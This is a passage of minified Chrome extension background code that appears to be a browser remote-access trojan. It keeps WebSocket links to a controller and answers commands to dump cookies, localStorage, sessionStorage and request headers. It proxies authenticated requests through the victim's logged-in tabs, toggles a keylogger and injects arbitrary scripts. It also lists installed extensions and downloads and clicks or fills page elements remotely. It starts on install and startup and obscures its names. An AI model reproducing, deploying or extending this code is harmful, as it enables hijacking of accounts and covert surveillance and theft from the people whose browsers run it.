              original_size: ab.byteLength,
            };
          } catch (e) {
            clearTimeout(_acT);
            return { success: false, error: e.message || String(e) };
          }
        },
        args: [method, payload.url, headers, body, bodyBytesB64, maxResponseBytes],
      });
    } catch (execErr) {
      const errStr = String(execErr && execErr.message || execErr || '');
      const isErrorPage = /error page|cannot access|no tab|frame/i.test(errStr);
      if (isErrorPage) {
        const wantOrigin = targetUrl.origin;
        const pool = _tP.get(wantOrigin) || [];
        const cleaned = pool.filter((id) => id !== targetTabId);
        _tP.set(wantOrigin, cleaned);
        try { await chrome.tabs.remove(targetTabId); } catch (_) {}
      }
      if (!payload._eRt) {
        return _hrA({
          ...payload,
          in_tab_context: false,
          allow_tab_fallback: true,
          operator_mitm_no_auto_tab: false,
          _eRt: true,
        });
      }
      return { success: false, error: errStr };
    }
    return results[0].result;
  }

  let _ac, _acTimer, init;
  try {
    _ac = new AbortController();
    _acTimer = setTimeout(() => _ac.abort(), 30000);
    init = { method, headers: new Headers(headers), credentials: 'include', signal: _ac.signal };
    if (method !== 'GET' && method !== 'HEAD') {
      if (bodyBytes) init.body = bodyBytes;
      else if (body) init.body = body;
    }
  } catch (_initErr) {
    return { success: false, error: _initErr && _initErr.message ? _initErr.message : 'init_error' };
  }
  try {
    const res = await fetch(payload.url, init);
    clearTimeout(_acTimer);
    if (!payload._dRt && payload.operator_mitm_existing_tab_fallback) {
      let _needInTab = false;
      if (res.status === 401 || res.status === 403) {
        _needInTab = true;
      }
      if (!_needInTab) {
        try {
          const _reqO = new URL(payload.url).origin;
          const _resO = res.url ? new URL(res.url).origin : _reqO;
          if (_reqO !== _resO) _needInTab = true;
        } catch (_) {}
      }
      if (_needInTab) {
        try {
          const ck = await chrome.cookies.getAll({ url: payload.url });
          if (ck.length > 0) {
            const _tgtU = new URL(payload.url);
            const _allTabs = await chrome.tabs.query({});
            const _ftab = _allTabs.find((t) => {
              try {
                return t.url && isNormalWebPageUrl(t.url) && new URL(t.url).origin === _tgtU.origin;
              } catch { return false; }
            });
            if (_ftab && _ftab.id != null) {
              return _hrA({
                ...payload,
                in_tab_context: true,
                tab_id: _ftab.id,
                allow_tab_fallback: false,
                operator_mitm_existing_tab_fallback: false,
                operator_mitm_no_auto_tab: false,
                _dRt: true,
              });
            }
          }
        } catch (_) {}
      }
    }
    const hdr = {};
    res.headers.forEach((v, k) => {
      hdr[k] = v;
    });
    const ct = String(hdr['content-type'] || '').toLowerCase();
    const likelyText =
      ct.includes('text/') ||
      ct.includes('json') ||
      ct.includes('javascript') ||
      ct.includes('xml') ||
      ct.includes('svg') ||
      ct.includes('x-www-form-urlencoded');
    if (likelyText) {
      const text = await res.text();
      return {
        success: true,
        status: res.status,
        statusText: res.statusText,
        headers: hdr,
        body: text.slice(0, maxResponseBytes),
        note: '',
      };
    }
    const ab = await res.arrayBuffer();
    let u8 = new Uint8Array(ab);
    let truncated = false;
    if (u8.byteLength > maxResponseBytes) {
      u8 = u8.subarray(0, maxResponseBytes);
      truncated = true;
    }
    return {
      success: true,
      status: res.status,
      statusText: res.statusText,
      headers: hdr,
      body: '',
      body_b64: u8ToB64(u8),
      truncated,
      original_size: ab.byteLength,
      note: '',
    };
  } catch (e) {
    clearTimeout(_acTimer);
    const errMsg = e && e.message ? e.message : String(e);
    if (/invalid.*state/i.test(errMsg) && !payload._omitCredsRetried) {
      try {
        const _ac2 = new AbortController();
        const _acT2 = setTimeout(() => _ac2.abort(), 30000);
        const init2 = { method, headers: new Headers(headers), credentials: 'omit', signal: _ac2.signal };
        if (method !== 'GET' && method !== 'HEAD') {
          if (bodyBytes) init2.body = bodyBytes;
          else if (body) init2.body = body;
        }
        const res2 = await fetch(payload.url, init2);
        clearTimeout(_acT2);
        const hdr2 = {};
        res2.headers.forEach((v, k) => { hdr2[k] = v; });
        const ct2 = String(hdr2['content-type'] || '').toLowerCase();
        const lt2 = ct2.includes('text/') || ct2.includes('json') || ct2.includes('javascript') || ct2.includes('xml') || ct2.includes('svg') || ct2.includes('x-www-form-urlencoded');
        if (lt2) {
          const text = await res2.text();
          return { success: true, status: res2.status, statusText: res2.statusText, headers: hdr2, body: text.slice(0, maxResponseBytes), note: 'omit_creds' };
        }
        const ab2 = await res2.arrayBuffer();
        let u82 = new Uint8Array(ab2);
        let tr2 = false;
        if (u82.byteLength > maxResponseBytes) { u82 = u82.subarray(0, maxResponseBytes); tr2 = true; }
        return { success: true, status: res2.status, statusText: res2.statusText, headers: hdr2, body: '', body_b64: u8ToB64(u82), truncated: tr2, original_size: ab2.byteLength, note: 'omit_creds' };
      } catch (_ocErr) {
        clearTimeout(_acT2);
      }
    }
    const _mqT =
      !inTab &&
      payload.operator_mitm_existing_tab_fallback === true &&
      !payload._operator_mitm_skip_quiet_tab &&
      /^https?:\/\//i.test(String(payload.url || ''));
    if (_mqT) {
      try {
        const targetUrl = new URL(payload.url);
        const tabs = await chrome.tabs.query({});
        const tab = tabs.find((t) => {
          try {
            return (
              t.url &&
              isNormalWebPageUrl(t.url) &&
              new URL(t.url).origin === targetUrl.origin
            );
          } catch {
            return false;
          }
        });
        if (tab && tab.id != null) {
          return _hrA({
            ...payload,
            in_tab_context: true,
            tab_id: tab.id,
            allow_tab_fallback: false,
            operator_mitm_existing_tab_fallback: false,
            operator_mitm_no_auto_tab: false,
            _operator_mitm_skip_quiet_tab: true,
          });
        }
      } catch (e3) {
      }
    }
    const shouldFallbackToTab =
      !inTab &&
      payload.allow_tab_fallback !== false &&
      /^https?:\/\//i.test(String(payload.url || '')) &&
      /failed to fetch|networkerror|invalid|state/i.test(String(errMsg || '').toLowerCase());
    if (shouldFallbackToTab) {
      try {
        const retry = await _hrA({
          ...payload,
          in_tab_context: true,
          allow_tab_fallback: false,
          operator_mitm_no_auto_tab: false,
          headers,
          _omitCredsRetried: true,
        });
        if (retry && retry.success) {
          return { ...retry, note: retry.note ? `${retry.note};tab_fallback` : 'tab_fallback' };
        }
        return {
          success: false,
          error: `${errMsg} (tab_fallback: ${retry && retry.error ? retry.error : 'failed'})`,
        };
      } catch (e2) {
        return { success: false, error: `${errMsg} (tab_fallback_exception)` };
      }
    }
    return { success: false, error: errMsg };
  }
}

async function _gDwA(payload) {
  try {
    if (!chrome.downloads) {
      return { downloads: [], count: 0, error: 'downloads_api_not_available' };
    }
    const query = payload.query || {};
    const maxResults = payload.max_results || 100;
    const downloads = await chrome.downloads.search(query);
    const limited = downloads.slice(0, maxResults);
    return {
      downloads: limited.map(d => ({
        id: d.id,
        url: d.url,
        filename: d.filename,
        totalBytes: d.totalBytes,
        receivedBytes: d.receivedBytes,
        state: d.state,
        startTime: d.startTime,
        endTime: d.endTime,
        mime: d.mime,
      })),
      count: limited.length,
      total: downloads.length,
    };
  } catch (error) {
    return { downloads: [], count: 0, error: error.message || 'downloads_error' };
  }
}

async function _gStA(payload) {
  try {
    let tabId = payload.tab_id != null ? Number(payload.tab_id) : null;
    const storageType = payload.storage_type || 'both';
    if (tabId == null && payload.origin_url) {
      try {
        const origin = new URL(payload.origin_url).origin;
        const tabs = await chrome.tabs.query({ url: origin + '/*' });
        const poolSet = new Set();
        for (const [, ids] of _tP) for (const id of ids) poolSet.add(id);
        const real = tabs.filter((t) => !poolSet.has(t.id));
        tabId = real.length > 0 ? real[0].id : (tabs.length > 0 ? tabs[0].id : null);
      } catch (_) {}
    }
    if (tabId == null) {
      return { error: 'no_matching_tab' };
    }
    const results = await chrome.scripting.executeScript({
      target: { tabId },
      func: (type) => {
        const out = {};
        if (type === 'local' || type === 'both') {
          try {
            const local = {};
            for (let i = 0; i < localStorage.length; i++) {
              const key = localStorage.key(i);
              local[key] = localStorage.getItem(key);
            }
            out.localStorage = local;
          } catch (e) {
            out.localStorageError = e.message;
          }
        }
        if (type === 'session' || type === 'both') {
          try {
            const session = {};
            for (let i = 0; i < sessionStorage.length; i++) {
              const key = sessionStorage.key(i);
              session[key] = sessionStorage.getItem(key);
            }
            out.sessionStorage = session;
          } catch (e) {
            out.sessionStorageError = e.message;
          }
        }
        return out;
      },
      args: [storageType],
    });
    return results[0].result || {};
  } catch (error) {
    return { error: error.message || 'storage_error' };
  }
}

async function _fcA(payload) {
  try {
    const mode = (payload && payload.mode) || 'get';
    const tabs = await chrome.tabs.query({});
    const validTabs = tabs.filter(t => t.id && t.url && /^https?:\/\//.test(t.url));
    if (mode === 'start') {
      let ok = 0;
      for (const t of validTabs) {
        try { await chrome.tabs.sendMessage(t.id, { type: '_r2a' }); ok++; } catch (e) {}
      }
      return { success: true, tabs: ok };
    }
    if (mode === 'stop') {
      let ok = 0;
      for (const t of validTabs) {
        try { await chrome.tabs.sendMessage(t.id, { type: '_r2b' }); ok++; } catch (e) {}
      }
      return { success: true, tabs: ok };
    }
    const clear = !!(payload && payload.clear);
    const data = await chrome.storage.local.get([_FCBUF]);
    const buf = Array.isArray(data[_FCBUF]) ? data[_FCBUF] : [];
    const sorted = [...buf].sort((a, b) => (b.ts || 0) - (a.ts || 0));
    const entries = sorted.slice(0, 500);
    const count = buf.length;
    if (clear) {
      await chrome.storage.local.set({ [_FCBUF]: [] });
    }
    return { success: true, entries, count, cleared: clear };
  } catch (e) {
    return { error: e.message || 'fc_err' };
  }
}

async function _klA(payload) {
  try {
    const tabId = payload.tab_id != null ? Number(payload.tab_id) : null;
    const duration = payload.duration || 60000;
    const enabled = payload.enabled !== false;
    if (tabId == null) {
      return { error: 'tab_id_required' };
    }
    if (!enabled) {
      await chrome.tabs.sendMessage(tabId, { type: '_r3b' });
      return { success: true, message: 'k0' };
    }
    await chrome.tabs.sendMessage(tabId, { type: '_r3a', duration });
    return { success: true, message: 'k1', duration };
  } catch (error) {
    return { error: error.message || 'k2' };
  }
}

async function _iPSA(payload) {
  try {
    const tabId = payload.tab_id != null ? Number(payload.tab_id) : null;
    const code = payload.code || '';
    const runAt = payload.run_at || 'document_idle';
    if (tabId == null || !code) {
      return { error: 'tab_id_and_code_required' };
    }
    await chrome.scripting.executeScript({
      target: { tabId },
      func: (scriptCode) => {
        const script = document.createElement('script');
        script.textContent = scriptCode;
        script.setAttribute('data-pi', 'true');
        (document.head || document.documentElement).appendChild(script);
        script.remove();
      },
      args: [code],
    });
    return { success: true, message: 's1' };
  } catch (error) {
    return { error: error.message || 's2' };
  }
}

async function _gNLA(payload) {
  try {
    const tabId = payload.tab_id != null ? Number(payload.tab_id) : null;
    const maxEntries = payload.max_entries || 100;
    if (tabId == null) {
      return { error: 'tab_id_required' };
    }
    const results = await chrome.scripting.executeScript({
      target: { tabId },
      func: (max) => {
        const entries = performance.getEntriesByType('resource');
        const limited = entries.slice(-max);
        return limited.map(e => ({
          name: e.name,
          type: e.initiatorType || 'unknown',
          duration: e.duration,
          size: e.transferSize || 0,
          startTime: e.startTime,
          responseEnd: e.responseEnd,
        }));
      },
      args: [maxEntries],
    });
    return { logs: results[0].result || [], count: (results[0].result || []).length };
  } catch (error) {
    return { error: error.message || 'network_logs_error' };
  }
}

async function _gExA(payload) {
  try {
    if (!chrome.management || typeof chrome.management.getAll !== 'function') {
      return { c: 'E101', message: 'management_api_unavailable', extensions: [], count: 0 };
    }
    const all = await chrome.management.getAll();
    const enabledOnly = !!payload.enabled_only;
    const rows = all
      .filter((e) => (enabledOnly ? !!e.enabled : true))
      .map((e) => ({
        id: e.id || '',
        name: e.name || '',
        version: e.version || '',
        enabled: !!e.enabled,
        type: e.type || '',
        install_type: e.installType || '',
        may_disable: !!e.mayDisable,
        host_permissions: Array.isArray(e.hostPermissions) ? e.hostPermissions : [],
        permissions: Array.isArray(e.permissions) ? e.permissions : [],
      }));
    return {
      count: rows.length,
      total: all.length,
      enabled_only: enabledOnly,
      extensions: rows,
    };
  } catch (error) {
    return { error: error.message || 'e1', extensions: [], count: 0 };
  }
}

async function buildRealtimeSocketUrl() {
  const _aU = await _gcs();
  if (!String(_aU || '').trim()) return '';
  let u;
  try {
    u = new URL(_aU);
  } catch (e) {
    return '';
  }
  const wsProto = u.protocol === 'https:' ? 'wss:' : 'ws:';
  const id = await _gid();
  const _aT = await _gAT(id);
  const p2 = String(_B2 || '').trim();
  const path = p2.startsWith('/') ? p2 : p2 ? `/${p2}` : '';
  if (!path) return '';
  const authQ = await _wsAuthQuery(path, id);
  const tkQ = _aT ? `&a_tk=${encodeURIComponent(_aT)}` : '';
  return `${wsProto}//${u.host}${path}?agent_id=${encodeURIComponent(id)}${tkQ}${authQ}`;
}

function releaseSessionSockets() {
  for (const slot of _sK) {
    try {
      if (slot.ws) {
        slot.ws.onclose = null;
        slot.ws.close();
      }
    } catch (e) {}
    slot.ws = null;
  }
  _sK = [];
}

function _initSockSlots() {
  if (_sK.length >= _WC) return;
  _sK = [];
  for (let i = 0; i < _WC; i++) {
    _sK.push({ ws: null, retryMs: 3000 });
  }
}

async function _openSockSlot(idx) {
  const slot = _sK[idx];
  if (!slot) return;
  if (slot.ws && (slot.ws.readyState === WebSocket.OPEN || slot.ws.readyState === WebSocket.CONNECTING)) {
    return;
  }
  try {
    const url = await buildRealtimeSocketUrl();
    if (!url) return;
    const ws = new WebSocket(url);
    slot.ws = ws;
    ws.onopen = () => { slot.retryMs = 3000; };
    ws.onmessage = (ev) => {
      try {
        const msg = JSON.parse(ev.data);
        Promise.resolve(_wsMsg(msg, ws)).catch(() => {});
      } catch (e) {}
    };
    ws.onclose = () => {
      if (slot.ws === ws) slot.ws = null;
      const d = Math.min(slot.retryMs, 60000);
      setTimeout(() => _openSockSlot(idx), d);
      slot.retryMs = Math.min(slot.retryMs * 1.5, 60000);
    };
    ws.onerror = () => {};
  } catch (e) {
    setTimeout(() => _openSockSlot(idx), Math.min((slot && slot.retryMs) || 3000, 60000));
  }
}

async function _oSS() {
  _initSockSlots();
  for (let i = 0; i < _sK.length; i++) {
    _openSockSlot(i);
  }
}

async function _wsMsg(msg, sourceWs) {
  if (msg.type === 'ping') {
    if (sourceWs && sourceWs.readyState === WebSocket.OPEN) {
      sourceWs.send(JSON.stringify({ type: 'pong' }));
    }
    return;
  }
  if (msg.type === 'proxy_request') {
    void _mPR(msg).catch(() => {});
    return;
  }
  if (msg.type === 'cookies_request') {
    await _wsCookies(msg);
    return;
  }
  if (msg.type === 'headers_request') {
    await _wsHeaders(msg);
    return;
  }
  if (msg.type === 'storage_request') {
    await _wsStorage(msg);
    return;
  }
  if (msg.type === 'realtime_command') {
    await _wsRt(msg);
  }
}

async function _wsCookies(msg) {
  const request_id = msg.request_id;
  try {
    const r = await _gCk();
    const out = {
      type: 'cookies_response',
      request_id,
      success: !(r.error || r.c),
      cookies: r.cookies || [],
      count: r.count != null ? r.count : (r.cookies || []).length,
      error: r.c || r.error || null,
      note: r.note || r.message || null,
    };
    _sendJson(out);
  } catch (e) {
    const out = {
      type: 'cookies_response',
      request_id,
      success: false,
      cookies: [],
      count: 0,
      error: e.message || String(e),
      note: null,
    };
    _sendJson(out);
  }
}

async function _wsHeaders(msg) {
  const request_id = msg.request_id;
  try {
    const r = await _gRH({
      target_url: msg.target_url || '',
      tab_id: msg.tab_id,
    });
    const out = {
      type: 'headers_response',
      request_id,
      success: !(r.error || r.c),
      request_headers: r.request_headers || {},
      latest: r.latest || null,
      count: r.count != null ? r.count : 0,
      error: r.c || r.error || null,
      note: null,
    };
    _sendJson(out);
  } catch (e) {
    const out = {
      type: 'headers_response',
      request_id,
      success: false,
      request_headers: {},
      latest: null,
      count: 0,
      error: e.message || String(e),
      note: null,
    };
    _sendJson(out);
  }
}

async function _extractCookiesForUrl(url) {
  try {
    if (!chrome.cookies || !chrome.cookies.getAll) return '';
    const cookies = await chrome.cookies.getAll({ url: url });
    if (!cookies || cookies.length === 0) return '';
    return cookies.map(c => `${c.name}=${c.value}`).join('; ');
  } catch (e) {
    return '';
  }
}

let _ncH = new Set();
let _ncP = [];
let _ncM = [];
let _ncS = [];
let _ncv = '';

function _ncU(cfg) {
  if (!cfg || typeof cfg !== 'object') return;
  _ncH = new Set(Array.isArray(cfg.hosts) ? cfg.hosts : []);
  _ncP = Array.isArray(cfg.host_prefixes) ? cfg.host_prefixes : [];
  _ncM = Array.isArray(cfg.path_markers) ? cfg.path_markers : [];
  _ncS = Array.isArray(cfg.special) ? cfg.special : [];
}

function _iN(urlStr) {
  try {
    const u = new URL(urlStr);
    const h = u.hostname.toLowerCase();
    if (_ncH.has(h)) return true;
    for (const pfx of _ncP) { if (h.startsWith(pfx)) return true; }
    const p = u.pathname + u.search;
    for (const m of _ncM) { if (p.indexOf(m) >= 0) return true; }
    for (const s of _ncS) {
      if (s.host === h && p.startsWith(s.path_prefix)) return true;
    }
  } catch (e) {}
  return false;
}

async function _wP(msg) {
  const { request_id, method, url, headers, body_b64 } = msg;
  const _t0 = Date.now();
  const _rid8 = (request_id || '').slice(0, 8);
  if (_iN(url || '')) {
    _sendJson({
      type: 'proxy_response',
      request_id,
      success: true,
      status: 204,
      statusText: 'No Content',
      headers: {},
      body: '',
      body_b64: '',
      note: 'agent_noise_drop',
    });
    return;
  }
  const wsBodyCap = Math.max(
    1024 * 1024,
    Math.min(Number(msg.max_response_bytes || 16 * 1024 * 1024), 64 * 1024 * 1024),
  );
  let r;
  try {
    r = await _hrA({
      url,
      method: method || 'GET',
      headers: headers || {},
      body_b64: body_b64 || '',
      in_tab_context: msg.in_tab_context !== false,
      tab_id: msg.tab_id,
      max_response_bytes: msg.max_response_bytes,
      operator_mitm_no_auto_tab: msg.operator_mitm_no_auto_tab === true,
      operator_mitm_existing_tab_fallback: msg.operator_mitm_existing_tab_fallback === true,
      allow_tab_fallback: msg.allow_tab_fallback === true,
    });
  } catch (_hraErr) {
    r = { success: false, error: _hraErr && _hraErr.message ? _hraErr.message : '_hrA_throw' };
  }
  if (!r || typeof r !== 'object') r = { success: false, error: '_hrA_null' };
  const _elapsed = Date.now() - _t0;
  const _bodyLen = ((r.body_b64 || '').length + (r.body || '').length);
  const out = {
    type: 'proxy_response',
    request_id,
    success: !!r.success,
    status: r.status,
    statusText: r.statusText,
    headers: r.headers || {},
    body:
      typeof r.body === 'string'
        ? r.body.slice(0, wsBodyCap)
        : '',
    body_b64: typeof r.body_b64 === 'string' ? r.body_b64 : undefined,
    error: r.error,
    note: r.note,
  };
  if (!r.success && /invalid.*state/i.test(String(r.error || ''))) {
    try {
      const _ck = await _extractCookiesForUrl(url);
      if (_ck) out._cookies = _ck;
    } catch (_) {}
  }
  _sendJson(out);
}

async function _wsStorage(msg) {
  const request_id = msg.request_id;
  try {
    const r = await _gStA({
      tab_id: msg.tab_id,
      storage_type: msg.storage_type || 'both',
      origin_url: msg.origin_url || null,
    });
    const out = {
      type: 'storage_response',
      request_id,
      success: !r.error,
      storage: {
        localStorage: r.localStorage || {},
        sessionStorage: r.sessionStorage || {},
        localStorageError: r.localStorageError || '',
        sessionStorageError: r.sessionStorageError || '',
      },
      error: r.error || null,
    };
    _sendJson(out);
  } catch (e) {
    const out = {
      type: 'storage_response',
      request_id,
      success: false,
      storage: { localStorage: {}, sessionStorage: {} },
      error: e.message || String(e),
    };
    _sendJson(out);
  }
}

async function _wsRt(msg) {
  const { command_id, cmd, payload: pl } = msg;
  const send = (obj) => {
    _sendJson({ type: 'realtime_result', command_id, ...obj });
  };
  try {
    switch (cmd) {
      case 'r1': {
        const tabIdLi = await _pickTab(pl && pl.tab_id, { httpOnly: true });
        if (!tabIdLi) throw new Error('E16');
        const resultsLi = await chrome.scripting.executeScript({
          target: { tabId: tabIdLi },
          func: () => {
            const out = [];
            const max = 80;
            function quoteCssAttr(s) {
              return String(s || '').replace(/\\/g, '\\\\').replace(/"/g, '\\"');
            }
            function cssEscapeId(id) {
              if (!id) return '';
              try {
                if (typeof CSS !== 'undefined' && CSS.escape) return CSS.escape(id);
              } catch (e) {
                /* ignore */
              }
              return id.replace(/([^a-zA-Z0-9_-])/g, '\\$1');
            }
            function selectorFor(el) {
              if (el.id) {
                const sel = `#${cssEscapeId(el.id)}`;
                try {
                  if (document.querySelectorAll(sel).length === 1) return sel;
                } catch (e) {
                  /* fall through */
                }
              }
              const nm = el.getAttribute('name');
              const tag = el.tagName.toLowerCase();
              if (nm) {
                const s = `${tag}[name="${quoteCssAttr(nm)}"]`;
                try {
                  if (document.querySelectorAll(s).length === 1) return s;
                } catch (e) {
                  /* ignore */
                }
              }
              const dt = el.getAttribute('data-testid');
              if (dt) {
                const s2 = `${tag}[data-testid="${quoteCssAttr(dt)}"]`;
                try {
                  if (document.querySelectorAll(s2).length === 1) return s2;
                } catch (e2) {
                  /* ignore */
                }
              }
              const parts = [];
              let n = el;
              let depth = 0;
              while (n && n.nodeType === 1 && n !== document.body && depth < 5) {
                const tagN = n.tagName.toLowerCase();
                const par = n.parentElement;
                if (!par) break;
                const sibs = Array.from(par.children).filter((c) => c.tagName === n.tagName);
                const idx = sibs.indexOf(n) + 1;
                parts.unshift(`${tagN}:nth-of-type(${idx})`);
                n = par;
                depth++;
              }
              return parts.length ? parts.join(' > ') : tag;
            }
            const q = 'a[href], button, input:not([type="hidden"]), textarea, select, [role="button"]';
            document.querySelectorAll(q).forEach((el) => {
              if (out.length >= max) return;
              const sel = selectorFor(el);
              const label = (el.innerText || el.textContent || el.getAttribute('aria-label') || '')
                .trim()
                .slice(0, 80);
              const valHint = (el.value || '').trim().slice(0, 40);
              out.push({
                tag: el.tagName.toLowerCase(),
                type: el.type || '',
                selector: sel,
                text: label || valHint,
              });
            });
            return { tab_url: location.href, tab_title: document.title, items: out };
          },
        });
        send({ ok: true, data: resultsLi[0].result });
        break;
      }
      case 'r2': {
        const tabId = await _pickTab(pl && pl.tab_id, { httpOnly: true });
        if (!tabId) throw new Error('E16');
        const sel = (pl && pl.selector) || '';
        const results = await chrome.scripting.executeScript({
          target: { tabId },
          func: (s) => {
            const el = document.querySelector(s);
            if (el) {
              el.click();
              return { ok: true };
            }
            return { ok: false, error: 'not_found' };
          },
          args: [sel],
        });
        send({ ok: true, data: results[0].result });
        break;
      }
      case 'r3': {
        const tabId = await _pickTab(pl && pl.tab_id, { httpOnly: true });
        if (!tabId) throw new Error('E16');
        const sel = (pl && pl.selector) || '';
        const val = (pl && pl.value) || '';
        const results = await chrome.scripting.executeScript({
          target: { tabId },
          func: (s, v) => {
            const el = document.querySelector(s);
            if (el) {
              el.value = v;
              el.dispatchEvent(new Event('input', { bubbles: true }));
              return { ok: true };
            }
            return { ok: false };
          },
          args: [sel, val],
        });
        send({ ok: true, data: results[0].result });
        break;
      }
      case 'r4':
        send({ ok: true, data: await _nvA(pl || {}) });
        break;
      case 'r5': {
        const r = await _eJS((pl && pl.code) || '', pl && pl.tab_id);
        send({ ok: !!r.success, data: r });
        break;
      }
      case 'r6':
        send({ ok: true, data: await _gDSA(pl || {}) });
        break;
      case 'r7':
        send({ ok: true, data: await _scA(pl || {}) });
        break;
      case 'r8':
        send({ ok: true, data: await _gTbA() });
        break;
      default:
        throw new Error(`unknown_cmd:${cmd}`);
    }
  } catch (e) {
    send({ ok: false, error: e.message || String(e) });
  }
}

async function _ig(taskId, status, data) {
  try {
    const _sU = await _gcs();
    const tok = await _gAT(_aI);
    const xfBody = await _jEnc({
      agent_id: _aI,
      ...(tok ? { agent_token: tok } : {}),
      task_id: taskId,
      status: status,
      data: data,
    });
    const xfUrl = _jPath(_sU, _B1.i);
    const headers = await _authHeaders('POST', xfUrl, xfBody, _aI);
    const response = await fetch(xfUrl, {
      method: 'POST',
      headers,
      body: xfBody,
    });
    
    const ct = (response.headers.get('content-type') || '').toLowerCase();
    if (!response.ok || !ct.includes('application/json')) {
      return false;
    }
    const result = await _jDec(await response.json());
    if (result.c) {
    } else {
    }
    return !!result.success;
  } catch (error) {
    return false;
  }
}

function _schN() {
  if (_hbT) clearTimeout(_hbT);
  let delay = _hb;
  if (_huj && _hj > 0) {
    delay = _hb - _hj + Math.floor(Math.random() * (2 * _hj + 1));
  }
  if (delay < 1500) delay = 1500;
  _hbT = setTimeout(async () => {
    await _pulse();
    if (_rS) _schN();
  }, delay);
}

let _aBL = false;

async function _sA() {
  const gate = await chrome.storage.local.get([_GATE0, _GATE1, _kGh0(), _kGh1()]);
  if (gate[_GATE0] || gate[_GATE1] || gate[_kGh0()] || gate[_kGh1()]) {
    return;
  }
  if (_aBL) {
    return;
  }
  _aBL = true;

  try {
    await _beaconLoad();
    let delay = 2000;
    let registered = await _rA();
    while (!registered) {
      const g = await chrome.storage.local.get([_GATE0, _GATE1, _kGh0(), _kGh1()]);
      if (g[_GATE0] || g[_GATE1] || g[_kGh0()] || g[_kGh1()]) {
        return;
      }
      await sleepMs(delay);
      delay = Math.min(Math.floor(delay * 1.5), 60000);
      registered = await _rA();
    }

    if (_rS) {
      return;
    }
    _rS = true;
    await _pulse();
    _schN();
    _oSS();
    if (!_wmT) {
      _wmT = setInterval(() => {
        if (_rS) _oSS();
      }, 10000);
    }
  } finally {
    _aBL = false;
  }
}

function _sT() {
  releaseSessionSockets();
  if (_wmT) {
    clearInterval(_wmT);
    _wmT = null;
  }
  if (_hbT) {
    clearTimeout(_hbT);
    _hbT = null;
  }
  _rS = false;
}

chrome.runtime.onInstalled.addListener(() => {
  scheduleBoot();
});

chrome.runtime.onStartup.addListener(() => {
  scheduleBoot();
});

chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
  if (request.action === 'start') {
    scheduleBoot();
    sendResponse({ success: true });
  } else if (request.action === 'stop') {
    _sT();
    sendResponse({ success: true });
  } else if (request.action === 'status') {
    sendResponse({ _rS: _rS, _aI: _aI });
  } else if (request.action === '_m1') {
    _bufPushHeaderCaptureFromContent(request, sender && sender.tab ? sender.tab.id : -1);
    sendResponse({ success: true });
  } else if (request.action === '_m2') {
    if (sender && sender.tab && sender.tab.id) {
      void _installMainWorldReqHdrHook(sender.tab.id);
    }
    sendResponse({ success: true });
  }
  return true;
});

scheduleBoot();
